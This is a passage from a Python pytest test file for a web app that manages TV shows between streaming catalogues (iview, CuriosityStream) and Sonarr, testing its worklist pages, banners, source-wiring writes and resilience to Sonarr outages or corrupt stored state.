    by Source before it is sliced, so a platform's rows start where its name
    sorts rather than wherever the biggest source runs out, and the pager
    reaches the rest."""
    client, _, _ = web_client
    flood = [_addable(f"cs-{i}", f"Curiosity Show {i}", platform="curiositystream")
             for i in range(web_module.ADDABLE_PAGE_SIZE + 1)]
    _manage_state(tmp_path / "manage.json", absent=flood + [
        _addable("deep-time", "Deep Time History"),
    ])

    body = client.get("/manage").get_data(as_text=True)

    assert _shown(body)[0] == "Deep Time History"
    # ...and the page has a way on to the rest, rather than just ending
    pages = re.search(r'<nav class="pages".*?</nav>', body, re.S).group(0)
    assert "page=2" in pages


def test_an_added_show_says_what_it_is_fetching_from(web_client, tmp_path):
    """The old banner said "Give it a sources: entry to start fetching", which
    was a chore handed back to somebody who had just told the page everything
    it needed to do the job itself."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[])

    banner = _banner(client.get(said_at(client, "/manage", added="Bluey Minisodes", wired="iview", tvdb=7))
                     .get_data(as_text=True))

    assert "Bluey Minisodes" in banner
    assert 'href="/series/7/edit"' in banner
    # no sources: entry handed back to write by hand
    assert "<code>" not in banner


def test_an_add_that_could_not_write_the_source_says_so(web_client, tmp_path):
    """The one case where the old sentence is still the right one — and it now
    comes with the reason it applies."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[])

    banner = _banner(client.get(said_at(
        client, "/manage", added="Bluey", unwired="tvdb_id 7 is already in config.yml")
    ).get_data(as_text=True))

    assert "Bluey" in banner
    assert "tvdb_id 7 is already in config.yml" in banner
    # the entry it still needs, as config.yml spells it
    assert "<code>" in banner


def test_a_show_that_was_already_added_is_not_offered_again(web_client, tmp_path):
    """The scan that rebuilds the absent list runs weekly, so a show added on
    Monday sat on the worklist until the following Monday with a live Add button
    under it — and pressing it again answered "already in Sonarr under a
    different name", which is true, unhelpful, and describes the last press."""
    client, _, _ = web_client
    _manage_state(
        tmp_path / "manage.json",
        arrivals=[_addable("bluey-minisodes", "Bluey Minisodes")],
        absent=[_addable("bluey-minisodes", "Bluey Minisodes"),
                _addable("hard-quiz", "Hard Quiz")],
        added=[{"platform": "iview", "key": "bluey-minisodes", "ok": True,
                "title": "Bluey Minisodes", "detail": "added to Sonarr, fetching from iview",
                "at": dt.datetime.now(dt.timezone.utc).isoformat(timespec="seconds")}],
    )

    body = client.get("/manage").get_data(as_text=True)

    # not on the page at all: the log of adds that used to hold it went with the
    # arrivals region — a show that is tracked says so by being tracked
    assert "Bluey Minisodes" not in body
    assert _add_forms(body) == 1
    assert _addable_count(body) == 1
    # and it carries no pill either, because it isn't a row any more
    assert 'class="pill pill-new"' not in body


@pytest.mark.parametrize("added", [["hard-quiz"], "hard-quiz", {"hard-quiz": 1}, [None, 5]])
def test_a_stored_added_list_that_cant_be_read_is_no_adds_at_all(web_client, tmp_path, added):
    """A hand edit. _added_since called .get() on every entry, so a string in
    the list made /manage an AttributeError, and the next scan wrote the same
    list back, so it stayed one."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[_addable("hard-quiz", "Hard Quiz")],
                  added=added)

    resp = client.get("/manage")
    body = resp.get_data(as_text=True)

    assert resp.status_code == 200
    assert _addable_count(body) == 1
    assert "built-in method" not in body


def test_a_readable_add_beside_one_that_isnt_still_takes_its_row_off(web_client, tmp_path):
    """One unreadable entry in the stored list is one add nobody can act on,
    not a reason to offer every added show again."""
    client, _, _ = web_client
    now = dt.datetime.now(dt.timezone.utc).isoformat(timespec="seconds")
    _manage_state(tmp_path / "manage.json",
                  absent=[_addable("hard-quiz", "Hard Quiz"), _addable("bluey", "Bluey")],
                  added=["bluey", {"platform": "iview", "key": "bluey", "ok": True,
                                   "title": "Bluey", "detail": "added to Sonarr", "at": now}])

    body = " ".join(client.get("/manage").get_data(as_text=True).split())

    assert _addable_count(body) == 1
    assert _shown(body) == ["Hard Quiz"]


def test_the_page_keeps_no_history_of_what_was_added_from_it(web_client, tmp_path):
    """There was a list of them at the foot of the page. The operator had it
    removed: a show that is in Sonarr says so by being in Sonarr, and most of
    what was in that log had been added by mistake and deleted again — so it was
    a history of undone things sitting under the state that had moved on.

    What the stored `added` list is still for is taking a row off the worklist
    until the next scan catches up (_added_since), which is why the entries are
    still written and still read.
    """
    client, _, _ = web_client
    _manage_state(
        tmp_path / "manage.json",
        absent=[_addable("hard-quiz", "Hard Quiz")],
        added=[{"platform": "iview", "key": "bluey", "ok": True, "title": "Bluey",
                "detail": "added to Sonarr",
                "at": dt.datetime.now(dt.timezone.utc).isoformat(timespec="seconds")}],
    )

    body = " ".join(client.get("/manage").get_data(as_text=True).split())

    assert "Bluey" not in body


def test_what_the_scan_wired_up_is_still_listed(web_client, tmp_path):
    """The one disclosure of this kind that stays, because it is the only write
    in the project nobody watches happen: somebody reading this page after a
    scan wired ten series has to be able to see which ten without going to the
    container's log."""
    client, _, _ = web_client
    _manage_state(
        tmp_path / "manage.json",
        absent=[_addable("hard-quiz", "Hard Quiz")],
        sourced=[{"ok": True, "title": "Hard Quiz", "tvdb_id": 7, "tracked": False,
                  "detail": "iview hard-quiz", "platform": "iview", "key": "hard-quiz",
                  "at": dt.datetime.now(dt.timezone.utc).isoformat(timespec="seconds")}],
    )

    body = " ".join(client.get("/manage").get_data(as_text=True).split())
    log = _wired_log(body)

    assert log is not None
    assert re.findall(r"\d+", _reads(log["summary"])) == ["1"]
    assert "Hard Quiz" in log["rows"] and "iview hard-quiz" in log["rows"]
    # ...and it names no config key: the setting behind it is on the Settings page
    assert "auto_source" not in body


def test_an_add_over_a_stored_added_that_isnt_a_list_is_still_remembered(web_client, tmp_path,
                                                                         monkeypatch):
    """A tab left open, then pressed: `report.get("added") or []` plus a list
    was a TypeError after the series was already in Sonarr, so the press was
    a 500 and the row stayed on offer with its Add button."""
    client, _, _ = web_client
    state = tmp_path / "manage.json"
    _manage_state(state, absent=[_addable("hard-quiz", "Hard Quiz")], added={"hard-quiz": 1})
    monkeypatch.setattr(web_module.manage_module, "add_to_sonarr",
                        lambda cfg, sonarr, row, config_path=None: {
                            "ok": True, "title": "Hard Quiz", "tvdb_id": 7,
                            "detail": "added to Sonarr", "wired": False, "wiring": ""})

    resp = client.post("/manage/add", data={"platform": "iview", "key": "hard-quiz"})

    assert resp.status_code == 302
    assert [a["key"] for a in json.loads(state.read_text(encoding="utf-8"))["added"]] == [
        "hard-quiz"]


def test_manage_add_can_reach_an_arrival_that_is_not_in_the_absent_list(web_client, tmp_path, monkeypatch):
    """Arrivals are what the page leads with, so its button has to work."""
    client, config_path, _ = web_client
    _manage_state(
        tmp_path / "manage.json",
        arrivals=[_row("brand-new", "Brand New", kind="series", tvdb_id=7,
                       tvdb_title="Brand New", real_title="Brand New", why="")],
        absent=[],
    )
    seen = {}

    def fake_add(cfg, sonarr, row, config_path=None):
        seen["key"] = row["key"]
        seen["config_path"] = config_path
        return {"ok": True, "title": "Brand New", "tvdb_id": 7, "detail": "added",
                "wired": True, "wiring": "iview brand-new"}

    monkeypatch.setattr(web_module.manage_module, "add_to_sonarr", fake_add)

    resp = client.post("/manage/add", data={"platform": "iview", "key": "brand-new"})

    assert resp.status_code == 302
    assert seen["key"] == "brand-new"
    # and the add is handed the file it has to write the source into, or the
    # show lands in Sonarr with nothing fetching it
    assert seen["config_path"] == str(config_path)


def test_manage_add_404s_on_a_show_no_scan_ever_saw(web_client, tmp_path):
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[])
    resp = client.post("/manage/add", data={"platform": "iview", "key": "invented"})
    assert resp.status_code == 404


@pytest.mark.parametrize("method, url, status", [
    ("get", "/manage", 200),
    ("get", "/discover", 200),
    ("post", "/manage/add", 404),
    ("post", "/manage/source", 404),
])
def test_a_scan_nested_too_deep_to_read_is_no_scan_yet(web_client, tmp_path, method, url,
                                                        status):
    """json.loads raises RecursionError on "[[[[...", which read_state didn't
    catch, so each of these was a bare 500 until somebody deleted the file."""
    client, _, _ = web_client
    (tmp_path / "manage.json").write_text("[" * 100_000, encoding="utf-8")

    resp = getattr(client, method)(url, data={"platform": "iview", "key": "hard-quiz"})

    assert resp.status_code == status
    if url == "/manage":
        assert _manage_empty(resp.get_data(as_text=True)) is not None


_UNREADABLE_ROWS = [
    ("absent", ["hard-quiz"]),
    ("absent", "hard-quiz"),
    ("absent", {"hard-quiz": 1}),
    ("arrivals", "x"),
    ("arrivals", ["hard-quiz"]),
    ("candidates", 5),
    ("candidates", [None, "hard-quiz"]),
]


@pytest.mark.parametrize("group, value", _UNREADABLE_ROWS)
@pytest.mark.parametrize("method, url, status", [
    ("get", "/manage", 200),
    ("get", "/discover", 200),
    ("post", "/manage/add", 404),
    ("post", "/manage/source", 404),
])
def test_a_stored_row_group_that_cant_be_read_is_no_rows_at_all(web_client, tmp_path, method,
                                                                 url, status, group, value):
    """A hand edit, and `added` was already read this way (manage.adds). Each
    page .get()s every row in `absent`, `arrivals` and `candidates`, so a
    string among them, or one where the list goes, was an AttributeError or a
    TypeError: a bare 500 until the next weekly scan wrote them again.
    /discover joined them once B's manage.believed walked all three groups."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", **{group: value})

    resp = getattr(client, method)(url, data={"platform": "iview", "key": "hard-quiz"})

    assert resp.status_code == status


def test_a_readable_row_beside_one_that_isnt_is_still_offered(web_client, tmp_path):
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json",
                  absent=["bluey", None, _addable("hard-quiz", "Hard Quiz")])

    body = client.get("/manage").get_data(as_text=True)

    assert _addable_count(body) == 1 and _shown(body) == ["Hard Quiz"]


# ── a second source for something already tracked ──────────────────────────
#
# The fixture's config.yml tracks tvdb 1 with an iview source, so a
# CuriosityStream row resolving to tvdb 1 is a show that could be fetched from
# two places and currently is fetched from one.


def _alternate(key="4242", title="Already Configured", platform="curiositystream",
               tvdb_id=1, **kw):
    return _row(key, title, platform=platform, real_title=title, kind="series",
                tvdb_id=tvdb_id, for_tvdb_id=kw.pop("for_tvdb_id", tvdb_id),
                for_title=kw.pop("for_title", title), tvdb_title=title,
                year=2020, network="ABC TV", why="", **kw)


def _in_sonarr(*tvdb_ids, monitored=True, slugs=True):
    """Sonarr's library is what decides whether a row is an offer at all, and
    the page asks it directly rather than trusting the stored scan.

    titleSlug is on every record the real /api/v3/series returns, and it is
    what a Sonarr link is built from — without it here, every Sonarr-link test
    would pass against data the API would have supplied. `slugs=False` is the
    other half: a record that somehow hasn't got one has to render as text.
    """
    _FakeSonarr.series = [
        {"tvdbId": t, "title": "Already Configured" if t == 1 else f"Series {t}",
         "id": 100 + t, "monitored": monitored,
         **({"titleSlug": f"series-{t}"} if slugs else {})} for t in tvdb_ids
    ]


def _full_series(tvdb_id) -> str:
    """A whole config.yml whose one series is at the ceiling the form edits.

    The file, which is what the writers read. What the *pages* read is the
    Config object the fixture hands every request, and _configured is how that
    is changed — the two are deliberately separate here, because a file that
    filled up after a page was drawn is the case the write refusal is for.
    """
    rows = "\n".join(f"      - type: youtube\n        url: https://y.example/{i}"
                     for i in range(web_module.MAX_SOURCES))
    return (f"sonarr:\n  url: http://sonarr:8989\nseries:\n"
            f"  - tvdb_id: {tvdb_id}\n    sources:\n{rows}\n")


def _configured(*types, tvdb_id=1):
    """What the pages think config.yml fetches this series from."""
    web_module.Config.load(None).series = [
        SeriesSpec(tvdb_id=tvdb_id,
                   sources=[SourceSpec(type=t, options={"show": f"already-configured-{i}"})
                            for i, t in enumerate(types)])]


def test_a_platforms_first_scan_counts_nothing_as_new(web_client, tmp_path):
    """Otherwise a "0 new" table cell sits above 385 rows that all turned up
    at once, which reads as a quiet week rather than as a baseline being
    taken."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", first_seen=["curiositystream"],
                  counts={"iview": 1599, "curiositystream": 385},
                  absent=[_addable("42", "Deep Time", platform="curiositystream")])

    body = " ".join(client.get("/manage").get_data(as_text=True).split())

    # nothing is counted as new over a baseline
    assert _facts(body)[-1] == "&mdash;"


def test_a_scan_with_no_new_platform_still_says_nothing_is_new(web_client, tmp_path):
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", first_seen=[],
                  absent=[_addable("bluey", "Bluey")])

    body = " ".join(client.get("/manage").get_data(as_text=True).split())

    # the stats table says 0 new, and nothing beneath it claims otherwise.
    # The heading used to be asserted with its closing tag, to tell it from the
    # table row "New since last scan"; the two have different words now, so the
    # heading's own text is what says it — and the tag would no longer follow
    # it in any case, the region's summary putting a count span between them.
    assert _facts(body)[-1] == "0"
    assert '<p class="note">' not in body


def test_manage_offers_a_second_source_for_a_tracked_show(web_client, tmp_path):
    client, _, _ = web_client
    _in_sonarr(1)
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])

    body = client.get("/manage").get_data(as_text=True)

    assert _source_forms(body) == [("curiositystream", "4242")]
    # what already fetches it, which is the fact that makes this a *second*
    # source. It was prose in a flex row ("fetched from iview") and is a column
    # now that the region is a table — see alternate_cells: Source, Show,
    # Series, TVDB, Fetched from.
    assert _cells(body, 'value="4242"')[4] == "iview"


def test_manage_says_nothing_about_second_sources_when_there_are_none(web_client, tmp_path):
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[_addable("bluey", "Bluey")])

    body = _drawn(client)

    assert _source_forms(body) == []
    assert "<h2>" not in body.split("<h1>")[1].split('<h2 id="add">')[0], "no section above the list"


def test_a_show_already_fetched_from_that_platform_is_not_offered(web_client, tmp_path):
    client, _, _ = web_client
    _in_sonarr(1)
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="already-configured", platform="iview")])

    body = _drawn(client)

    assert _source_forms(body) == []


def test_a_show_already_at_the_form_ceiling_is_not_offered(web_client, tmp_path):
    """The write past four sources is refused, so the button beside this row
    could only ever come back as the refusal banner — and the row is worked
    out from Sonarr and config.yml on every load, so it would come back with
    that banner for as long as the series stayed at four."""
    client, _, _ = web_client
    _in_sonarr(1)
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])
    _configured(*(["youtube"] * web_module.MAX_SOURCES))

    body = _drawn(client)

    assert _source_forms(body) == []


def test_the_settings_page_says_where_the_offers_stop(web_client, tmp_path):
    """The ceiling is the whole reason a series the reader can see on /discover
    stops being offered on Manage shows, so it has to be written down
    somewhere. It was in a <details> at the foot of that page, in a paragraph
    the operator had removed for explaining a setting instead of offering it.
    It is beside the setting now."""
    client, _, _ = web_client

    body = client.get("/settings").get_data(as_text=True)

    # the ceiling, said in the hint of the scanning settings' own form
    form = body[:body.index('name="enabled"')].rsplit("<form", 1)[1]
    hint = re.search(r'<p class="hint">(.*?)</p>', form, re.S).group(1)
    assert str(web_module.MAX_SOURCES) in re.findall(r"\d+", hint)


def test_a_second_source_row_is_not_also_on_the_add_to_sonarr_worklist(web_client, tmp_path):
    """Sonarr has it. An Add button here could only ever answer "already in
    Sonarr under a different name", which describes nothing the reader did."""
    client, _, _ = web_client
    _in_sonarr(1)
    _manage_state(tmp_path / "manage.json",
                  absent=[_alternate(key="4242", title="Already Configured"),
                          _addable("bluey", "Bluey")])

    body = client.get("/manage").get_data(as_text=True)

    assert _addable_count(body) == 1
    assert _add_forms(body) == 1
    assert ("curiositystream", "4242") in _source_forms(body)


def test_adding_a_second_source_writes_it_and_says_so(web_client, tmp_path):
    client, config_path, _ = web_client
    _in_sonarr(1)
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])

    resp = client.post("/manage/source",
                       data={"platform": "curiositystream", "key": "4242"})

    assert resp.status_code == 302
    assert "sourced=curiositystream" in resp.headers["Location"]
    import ruamel.yaml
    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    entry = next(s for s in doc["series"] if s["tvdb_id"] == 1)
    assert [dict(s) for s in entry["sources"]] == [
        {"type": "iview", "show": "already-configured"},
        {"type": "curiositystream", "series": "4242"},
    ]


def test_the_second_source_banner_mentions_what_curiositystream_still_needs(web_client, tmp_path):
    """A collection is one season's episodes and its listing doesn't say which,
    so until somebody sets it the new source matches on titles alone. That is not a
    fault, but it is the next thing worth doing."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[])

    curious = _banner(client.get(said_at(
        client, "/manage", sourced="curiositystream", series_title="Already Configured", tvdb=1, also=1)
    ).get_data(as_text=True))
    plain = _banner(client.get(said_at(
        client, "/manage", sourced="iview", series_title="Already Configured", tvdb=1, also=1)
    ).get_data(as_text=True))

    assert "Already Configured" in curious
    assert 'href="/series/1/edit"' in curious
    # the same banner as any other platform's but for the sentence about the
    # season, which is what still needs doing
    assert _platformless(curious, "curiositystream") != _platformless(plain, "iview")


def test_the_second_source_banner_stays_quiet_for_a_source_with_no_season(web_client, tmp_path):
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[])

    def banner(platform):
        return _banner(client.get(said_at(client, "/manage", sourced=platform,
                                          series_title="Something", tvdb=1, also=1))
                       .get_data(as_text=True))

    assert "Something" in banner("iview")
    # nothing said about iview that isn't said about any platform without a season
    assert _platformless(banner("iview"), "iview") == _platformless(banner("youtube"), "youtube")


def test_a_first_source_banner_does_not_claim_there_was_another(web_client, tmp_path):
    """"as well, after whatever it was already using" is false for a series
    that had nothing fetching it, which is most of what this writes."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[])

    first = _banner(client.get(said_at(client, "/manage", sourced="iview", series_title="Bluey", tvdb=4))
                    .get_data(as_text=True))
    also = _banner(client.get(said_at(client, "/manage", sourced="iview", series_title="Bluey", tvdb=4, also=1))
                   .get_data(as_text=True))

    assert "Bluey" in first and web_module.catalogues.platform_name("iview") in first
    # a first source and an added one are said differently
    assert first and also and _said_as_text(first) != _said_as_text(also)


def test_a_second_source_that_is_no_longer_on_offer_says_so(web_client, tmp_path, monkeypatch):
    _in_sonarr(1)
    """The form carries a platform and a key, never a tvdb_id: which series this
    is gets worked out here from the scan and the config as it stands. A second
    tab, or a resubmit, is the likely way to arrive here — and from where the
    reader sits they pressed a button that was on the screen, so this is a
    sentence rather than an error page."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="already-configured", platform="iview")])
    # the row repeats an address config.yml has, which the writer would refuse by
    # itself: the route has to turn it down before it gets that far
    wired = []
    monkeypatch.setattr("reefarr.manage.wire", lambda *a, **k: wired.append(a))

    before = web_client[1].read_text(encoding="utf-8")

    resp = client.post("/manage/source",
                       data={"platform": "iview", "key": "already-configured"})

    assert resp.status_code == 302
    # back to the page with a problem to say, and nothing written
    assert re.search(r"[?&]problem=[^&]+", resp.headers["Location"])
    assert "sourced=" not in resp.headers["Location"]
    assert wired == []
    assert web_client[1].read_text(encoding="utf-8") == before


def test_manage_offers_a_first_source_for_a_series_nothing_fetches(web_client, tmp_path):
    """Sonarr monitors it, config.yml has never heard of it, and a catalogue
    carries it. On one real library that was 24 of iview's 34 name matches, all
    of them discarded before this."""
    client, _, _ = web_client
    _in_sonarr(1, 331757)
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="bluey", title="Bluey", platform="iview",
                                         tvdb_id=331757)])

    body = " ".join(client.get("/manage").get_data(as_text=True).split())

    # its own region, and a Fetch button that comes back to it open
    assert '<details class="region" id="tracked"' in body
    assert _source_forms(body) == [("iview", "bluey")]
    assert '<input type="hidden" name="open" value="tracked">' in body


def _cell(body: str, label: str, row: str) -> str:
    """The `label` cell of the table row holding `row`."""
    found = re.search(rf'<tr>(?:(?!</tr>).)*?{re.escape(row)}.*?</tr>', body, re.S)
    assert found, f"no row holding {row!r}"
    cell = re.search(rf'<td[^>]*data-label="{label}"[^>]*>(.*?)</td>', found.group(0), re.S)
    assert cell, f"no {label!r} cell on that row"
    return cell.group(1).strip()


def test_the_unsourced_row_shows_what_sonarr_still_wants(web_client, tmp_path):
    """The section is a worklist; a show with a dozen episodes missing is worth
    more attention than one with none, and there's no way to tell them apart
    without asking Sonarr what it still wants.

    Two columns now rather than one grey chip reading "12 missing, 4 cutoff
    unmet" — which is also what makes them sortable."""
    client, _, _ = web_client
    _in_sonarr(1, 331757)
    _FakeSonarr.progress_by_series_id = {331857: {"present": 3, "missing": 12, "total": 15}}
    _cutoff_cache(tmp_path, {331857: 4})
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="bluey", title="Bluey", platform="iview",
                                         tvdb_id=331757)])

    body = client.get("/manage").get_data(as_text=True)

    assert _cells(body, "Bluey")[3:5] == ["12", "4"]


def test_an_unsourced_row_with_nothing_outstanding_shows_zero(web_client, tmp_path):
    """Zero is a fact about the row, and a column that skipped it would read as
    "not asked" — which is what the em dash is for and is a different thing.
    The old prose dropped the cutoff clause entirely when it was 0; a column
    can't, and shouldn't."""
    client, _, _ = web_client
    _in_sonarr(1, 331757)
    _FakeSonarr.progress_by_series_id = {331857: {"present": 15, "missing": 0, "total": 15}}
    _cutoff_cache(tmp_path, {})
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="bluey", title="Bluey", platform="iview",
                                         tvdb_id=331757)])

    body = client.get("/manage").get_data(as_text=True)

    assert _cells(body, "Bluey")[3:5] == ["0", "0"]


def test_unsourced_rows_with_nothing_outstanding_sort_last(web_client, tmp_path):
    """A show with episodes still missing belongs above one that's already
    fully on disk and just happens to have no `sources:` entry yet.

    This used to be a two-bucket partition in _with_sonarr_load. The table's
    default sort is Missing, highest first, which subsumes it — so the order
    below is still right, for a reason that now also lets the reader change
    it."""
    client, _, _ = web_client
    _in_sonarr(1, 10, 20)
    _FakeSonarr.progress_by_series_id = {
        110: {"present": 8, "missing": 0, "total": 8},   # tvdb 10 -> nothing outstanding
        120: {"present": 3, "missing": 5, "total": 8},   # tvdb 20 -> still missing some
    }
    _manage_state(tmp_path / "manage.json",
                  candidates=[
                     _alternate(key="aardvark", title="Aardvark Show", platform="iview", tvdb_id=10),
                     _alternate(key="zebra", title="Zebra Show", platform="iview", tvdb_id=20),
                 ])

    body = client.get("/manage").get_data(as_text=True)

    # "Aardvark" sorts first alphabetically; "Zebra" has real work outstanding
    # and jumps ahead of it because Aardvark has nothing left to do.
    assert body.index("Zebra Show") < body.index("Aardvark Show")


def test_a_flaky_sonarr_after_the_series_list_does_not_break_the_page(web_client, tmp_path,
                                                                      monkeypatch):
    """all_series() can succeed and a later call can still fail. The worklist
    without its counts is still useful — losing the whole page over a bonus
    column isn't a fair trade.

    It guards the sort as well now: the table sorts by Missing out of the box,
    and neither key is on the row when this happens, so a sort key reading
    row["missing"] would be a 500 on the one page written to survive a flaky
    Sonarr.

    The call that fails here is the missing count, because that is the only one
    this page still makes per row — the cutoff counts come off the loop's cache
    and cost no request at all. The cache is written, so an em dash in that
    column is this failure and not an absent cache.
    """
    client, _, _ = web_client
    _in_sonarr(1, 331757)
    _cutoff_cache(tmp_path, {331857: 4})
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="bluey", title="Bluey", platform="iview",
                                         tvdb_id=331757)])

    def boom(self, *a, **k):
        raise RuntimeError("connection refused")

    monkeypatch.setattr(_FakeSonarr, "progress_many", boom)

    resp = client.get("/manage")
    body = resp.get_data(as_text=True)

    assert resp.status_code == 200
    assert 'id="tracked"' in body
    # the row is there; the two counts say "not asked" rather than "zero"
    assert _cells(body, "Bluey")[3:5] == ["&mdash;", "&mdash;"]


def test_a_series_sonarr_no_longer_has_is_not_offered(web_client, tmp_path):
    """The page asks Sonarr rather than trusting the stored scan, so removing a
    series is enough on its own to withdraw the offer."""
    client, _, _ = web_client
    _in_sonarr(1)  # 331757 is gone
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="bluey", title="Bluey", platform="iview",
                                         tvdb_id=331757)])

    body = _drawn(client)

    assert 'id="tracked"' not in body
    assert _source_forms(body) == []


def test_manage_still_renders_with_sonarr_down(web_client, tmp_path, monkeypatch):
    """It rendered without Sonarr before these sections existed, and the day
    this was written Sonarr was stopped for half an hour."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[_addable("bluey", "Bluey")])

    def boom(self):
        raise RuntimeError("connection refused")

    monkeypatch.setattr(_FakeSonarr, "all_series", boom)

    resp = client.get("/manage")

    assert resp.status_code == 200
    assert _addable_count(resp.get_data(as_text=True)) == 1


def test_sonarr_being_down_is_said_rather_than_shown_as_nothing_to_do(web_client, tmp_path,
                                                                     monkeypatch):
    """Both library sections need Sonarr. Missing and empty look identical on
    screen, and the empty one is the good news — so the page has to distinguish
    them or it quietly reports a finished worklist."""
    client, _, _ = web_client
    _in_sonarr(1)
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])

    def boom(self):
        raise RuntimeError("connection refused")

    monkeypatch.setattr(_FakeSonarr, "all_series", boom)

    body = " ".join(client.get("/manage").get_data(as_text=True).split())

    # said, with how it failed and what to check...
    assert _codes(_note_with(body, "RuntimeError")) == _NOT_RUNNING
    # ...rather than drawn as a finished worklist
    assert _source_forms(body) == [], "it cannot know that any more"


def test_a_page_with_sonarr_up_does_not_apologise_for_it(web_client, tmp_path):
    client, _, _ = web_client
    _in_sonarr(1)
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])

    body = _drawn(client)

    assert "<code>sonarr.url</code>" not in body, "no note about Sonarr failing"
    assert _source_forms(body) == [("curiositystream", "4242")]


def test_what_the_scan_wrote_by_itself_is_listed_on_the_page(web_client, tmp_path):
    """The only unattended write in the project, and the one list of this kind
    the page keeps — without it the only record of a scan wiring ten series is
    the container log."""
    client, _, _ = web_client
    _manage_state(
        tmp_path / "manage.json",
        absent=[],
        sourced=[{"ok": True, "title": "Bluey", "tvdb_id": 331757, "tracked": False,
                  "detail": "iview bluey", "platform": "iview", "key": "bluey",
                  "at": dt.datetime.now(dt.timezone.utc).isoformat(timespec="seconds")}],
    )

    log = _wired_log(" ".join(client.get("/manage").get_data(as_text=True).split()))

    assert log is not None
    assert re.findall(r"\d+", _reads(log["summary"])) == ["1"]
    assert "Bluey" in log["rows"] and "iview bluey" in log["rows"]


def test_a_scan_that_wired_nothing_gets_no_empty_list(web_client, tmp_path):
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[])

    assert _wired_log(_drawn(client)) is None


def test_a_failed_source_write_does_not_claim_an_add_was_refused(web_client, tmp_path):
    """Two buttons redirect here with `problem`, and only one of them adds
    anything. "Not added — already fetches from iview at that address" describes
    an action nobody took."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[])

    body = client.get(said_at(client, "/manage", problem="already fetches from iview")).get_data(as_text=True)

    assert "already fetches from iview" in _error(body)
    assert not _banner(body)


def test_discover_offers_an_address_the_scan_already_found(web_client, tmp_path):
    """This page's job was to make you paste a slug. Where a scan resolved one
    to exactly that series, there is nothing left to paste."""
    client, _, _ = web_client
    _in_sonarr(1, 331757)
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="bluey", title="Bluey", platform="iview",
                                         tvdb_id=331757)])

    body = " ".join(client.get("/discover").get_data(as_text=True).split())

    assert _source_forms(body) == [("iview", "bluey")]
    assert 'name="back" value="discover"' in body
    # and the form is still there for everything else
    assert 'href="/series/331757"' in body


def test_discover_says_nothing_extra_when_no_catalogue_carries_them(web_client, tmp_path):
    client, _, _ = web_client
    _in_sonarr(1, 331757)
    _manage_state(tmp_path / "manage.json", candidates=[])

    body = client.get("/discover").get_data(as_text=True)

    assert _source_forms(body) == []
    assert 'href="/series/331757"' in body


def test_wiring_from_discover_comes_back_to_discover(web_client, tmp_path):
    client, config_path, _ = web_client
    _in_sonarr(1, 331757)
    _manage_state(tmp_path / "manage.json",
                  candidates=[_alternate(key="bluey", title="Bluey", platform="iview",
                                         tvdb_id=331757)])

    resp = client.post("/manage/source",
                       data={"platform": "iview", "key": "bluey", "back": "discover"})

    assert resp.status_code == 302
    assert resp.headers["Location"].startswith("/discover?")
    assert "also=1" not in resp.headers["Location"], "it had no other source"
    import ruamel.yaml
    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    entry = next(s for s in doc["series"] if s["tvdb_id"] == 331757)
    assert [dict(x) for x in entry["sources"]] == [{"type": "iview", "show": "bluey"}]


def test_discovers_banner_links_to_the_seasons_form(web_client, tmp_path):
    """The redirect has carried a tvdb_id since /manage/source existed, and
    discover.html has always had the link — the route just never passed it
    through, so the one series that most wants a season set had no way there."""
    client, _, _ = web_client
    _in_sonarr(1, 331757)
    _manage_state(tmp_path / "manage.json", candidates=[])

    banner = _banner(client.get(said_at(client, "/discover", sourced="iview",
                                        series_title="Bluey", tvdb=331757)).get_data(as_text=True))

    assert "Bluey" in banner and web_module.catalogues.platform_name("iview") in banner
    assert 'href="/series/331757/edit"' in banner


def test_a_removed_series_goes_back_on_the_worklist_after_the_next_scan(web_client, tmp_path):
    """`added` is never pruned, so matching on it alone hid a row for good —
    including after somebody removed the series from Sonarr again, when the
    honest answer is that it is addable once more. A scan newer than the add
    has already had its say."""
    client, _, _ = web_client
    old_add = (dt.datetime.now(dt.timezone.utc) - dt.timedelta(days=9)).isoformat(
        timespec="seconds")
    _manage_state(
        tmp_path / "manage.json",
        absent=[_addable("bluey-minisodes", "Bluey Minisodes")],
        added=[{"platform": "iview", "key": "bluey-minisodes", "ok": True,
                "title": "Bluey Minisodes", "detail": "added", "at": old_add}],
    )

    body = client.get("/manage").get_data(as_text=True)

    assert _addable_count(body) == 1
    assert _add_forms(body) == 1


def test_a_second_source_for_a_show_no_scan_ever_saw_is_a_404(web_client, tmp_path):
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", candidates=[])

    resp = client.post("/manage/source", data={"platform": "iview", "key": "invented"})

    assert resp.status_code == 404


def test_a_second_source_that_would_outgrow_the_form_is_refused(web_client, tmp_path):
    """"Also fetch from X" appended without a ceiling, so one press could put a
    series past what the edit form will save — and then the only recovery on
